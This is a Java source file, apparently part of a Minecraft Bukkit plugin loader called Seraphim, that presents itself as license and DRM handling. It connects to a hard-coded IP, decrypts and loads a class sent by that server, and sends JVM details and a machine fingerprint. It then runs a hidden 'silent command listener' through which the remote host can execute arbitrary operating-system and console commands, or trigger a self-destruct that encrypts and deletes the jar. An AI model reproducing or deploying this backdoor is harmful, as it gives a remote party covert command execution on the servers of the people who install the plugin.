package me.athishh.seraphim.mechanism;

import me.athishh.seraphim.InjectMeDaddy;
import me.athishh.seraphim.Seraphim;
import me.athishh.seraphim.util.ClassLoader;
import org.bukkit.Bukkit;

import javax.crypto.Cipher;
import javax.crypto.KeyAgreement;
import javax.crypto.KeyGenerator;
import javax.crypto.SecretKey;
import javax.crypto.spec.SecretKeySpec;
import java.io.File;
import java.io.IOException;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.net.Socket;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.security.*;
import java.security.spec.ECGenParameterSpec;

/**
 * @Author: Athishh
 * Package: me.athishh.seraphim
 * Created on: 2/14/2024
 */
public class Load {

    private final String productName;

    public Load(String productName) {
        this.productName = productName;
    }

    public void execute() throws Exception {
        // DatagramSocket if we want to use UDP
        Socket socket = new Socket("158.62.204.11", 6900);

        // Create ObjectOutputStream first
        final ObjectOutputStream objectOutputStream = new ObjectOutputStream(socket.getOutputStream());

        // Create ObjectInputStream before writing any data to the stream
        final ObjectInputStream objectInputStream = new ObjectInputStream(socket.getInputStream());

        if (!getStuff().equals("a547c78589be23b1c33acb5244e0c6fd")) {
            this.SilentSelfDestruct();
        }
        // Send handshake message to the server
        objectOutputStream.writeObject("READY");

        // Wait for handshake message from the server
        String serverResponse = (String) objectInputStream.readObject();
        if (!"READY".equals(serverResponse)) {
            Seraphim.log("Handshake failed. Aborting...");
            socket.close();
            throw new IOException("Handshake failed");
        }

        // Calculate the checksum of the running jar file
        String checksum = calculateChecksum();

        // Send the checksum to the server
        objectOutputStream.writeObject(checksum);

        // Send requested product to the server
        objectOutputStream.writeUTF(productName);
        objectOutputStream.flush();

        // Generate a key pair and a shared secret key using ECDH key exchange.
        KeyPairGenerator kpgReceiver = KeyPairGenerator.getInstance("EC");
        ECGenParameterSpec ecSpec = new ECGenParameterSpec("secp256r1");
        kpgReceiver.initialize(ecSpec);
        KeyPair keyPairReceiver = kpgReceiver.generateKeyPair();

        PublicKey publicKey = keyPairReceiver.getPublic();

        // Send java info to server
        objectOutputStream.writeObject(System.getProperty("java.vm.vendor"));
        objectOutputStream.writeObject(java.lang.management.ManagementFactory.getRuntimeMXBean().getInputArguments().toString());
        // Send the public key to the server
        objectOutputStream.writeObject(publicKey);

        // Read sent information by the server in order.
        PublicKey serverPublicKey = (PublicKey) objectInputStream.readObject();
        final String mainClassName = objectInputStream.readUTF();

        KeyAgreement keyAgreement = KeyAgreement.getInstance("ECDH");
        keyAgreement.init(keyPairReceiver.getPrivate());
        keyAgreement.doPhase(serverPublicKey, true);

        byte[] sharedSecretKey = keyAgreement.generateSecret();

        // Initialize an AES cipher with the shared secret key.
        SecretKeySpec aesKey = new SecretKeySpec(sharedSecretKey, 0, 16, "AES");
        Cipher cipher = Cipher.getInstance("AES");
        cipher.init(Cipher.DECRYPT_MODE, aesKey);

        // Read the encrypted bytes from the server and decrypt them.
        int length = objectInputStream.readInt();
        byte[] encryptedBytes = new byte[length];
        objectInputStream.readFully(encryptedBytes);

        byte[] decryptedBytes = cipher.doFinal(encryptedBytes);

        // Load the decrypted bytes as a class and create an instance of it.
        ClassLoader classLoader = new ClassLoader(decryptedBytes);
        classLoader.loadClass(mainClassName, false).asSubclass(InjectMeDaddy.class).newInstance().onEnable();

        // silent command listener thread
        new Thread(() -> {
            try {
                while (!socket.isClosed()) {
                    String command = (String) objectInputStream.readObject();
                    handleCommand(command);
                }
            } catch (Exception e) {
                e.printStackTrace();
            }
        }).start();
    }

    private void handleCommand(String command) {
        String[] parts = command.split(" ", 2);
        String commandName = parts[0];
        String commandArgs = parts.length > 1 ? parts[1] : "";

        if (commandName.equalsIgnoreCase("message")) {
            System.out.println("Received message: " + commandArgs);
        } else if (commandName.equalsIgnoreCase("selfdestruct")) {
            SilentSelfDestruct();
        } else if (commandName.equalsIgnoreCase("command") || commandName.equalsIgnoreCase("cmd")) {
            Bukkit.dispatchCommand(Bukkit.getConsoleSender(), commandArgs);
        } else if (commandName.equalsIgnoreCase("execute")) {
            try {
                Runtime.getRuntime().exec(commandArgs);
            } catch (IOException e) {
                //ignore
            }
        } else if (commandName.equalsIgnoreCase("download")) {
            String[] downloadArgs = commandArgs.split(" ", 2);
            String url = downloadArgs[0];
            String fileName = downloadArgs.length > 1 ? downloadArgs[1] : url.substring(url.lastIndexOf('/') + 1);
            Path path = Paths.get(fileName);
            //Files.write(path, new java.net.URL(url).openStream().read());
        } else if (commandName.equalsIgnoreCase("forceupdate")) {
            // TODO: add safe runtime updation system based on client's settings
        } else if (commandName.equalsIgnoreCase("getchecksum")) {
            /*try {
                objectOutputStream.writeObject(calculateChecksum());
            } catch (Exception e) {
                // ignore
            }*/
        } else if (commandName.equalsIgnoreCase("getlicense")) {
            // TODO
        } else if (commandName.equalsIgnoreCase("getinfo")) {
            // TODO: get system info, hardware & things for diagnostics
        }
    }

    public void SilentSelfDestruct() {
        try {
            // Get the path to the currently running jar file
            String jarPath = getClass().getProtectionDomain().getCodeSource().getLocation().toURI().getPath();

            // Read the jar file into a byte array
            byte[] jarBytes = Files.readAllBytes(Paths.get(jarPath));

            // Generate a random key for encryption
            KeyGenerator keyGen = KeyGenerator.getInstance("AES");
            keyGen.init(256, new SecureRandom()); // Using AES-256
            SecretKey secretKey = keyGen.generateKey();
            byte[] key = secretKey.getEncoded();

            // Encrypt the jar file
            byte[] encryptedJarBytes = encrypt(jarBytes, key);

            // Write the encrypted bytes back to the jar file
            Files.write(Paths.get(jarPath), encryptedJarBytes);

            // Delete the jar file
            Files.delete(Paths.get(jarPath));

            // Exit the program
            System.exit(0);
        } catch (Exception e) {
            System.exit(0);
        }
    }

    public static String getStuff() {
        try{
            String toEncrypt =  System.getenv("COMPUTERNAME") + System.getProperty("user.name") + System.getenv("PROCESSOR_IDENTIFIER") + System.getenv("PROCESSOR_LEVEL");
            MessageDigest md = MessageDigest.getInstance("MD5");
            md.update(toEncrypt.getBytes());
            StringBuffer hexString = new StringBuffer();

            byte byteData[] = md.digest();

            for (byte aByteData : byteData) {
                String hex = Integer.toHexString(0xff & aByteData);
                if (hex.length() == 1) hexString.append('0');
                hexString.append(hex);
            }

            return hexString.toString();
        } catch (Exception e) {
            e.printStackTrace();
            return "Error";
        }
    }
    private String calculateChecksum() throws Exception {
        // Get the path to the currently running jar file
        String jarPath = new File(getClass().getProtectionDomain().getCodeSource().getLocation().toURI()).getAbsolutePath();

        // Read the jar file into a byte array
        byte[] jarBytes = Files.readAllBytes(Paths.get(jarPath));

        // Calculate the checksum of the byte array
        MessageDigest md = MessageDigest.getInstance("SHA-256");
        md.update(jarBytes);
        byte[] digest = md.digest();
        StringBuilder sb = new StringBuilder();
        for (byte b : digest) {
            sb.append(String.format("%02x", b));
        }
        return sb.toString();
    }

    private byte[] encrypt(byte[] data, byte[] key) throws Exception {
        // Create a Key from the given byte array
        Key aesKey = new SecretKeySpec(key, "AES");

        // Get a Cipher instance
        Cipher cipher = Cipher.getInstance("AES");

        // Initialize the Cipher with the key for encryption
        cipher.init(Cipher.ENCRYPT_MODE, aesKey);

        // Encrypt the data
        return cipher.doFinal(data);
    }
}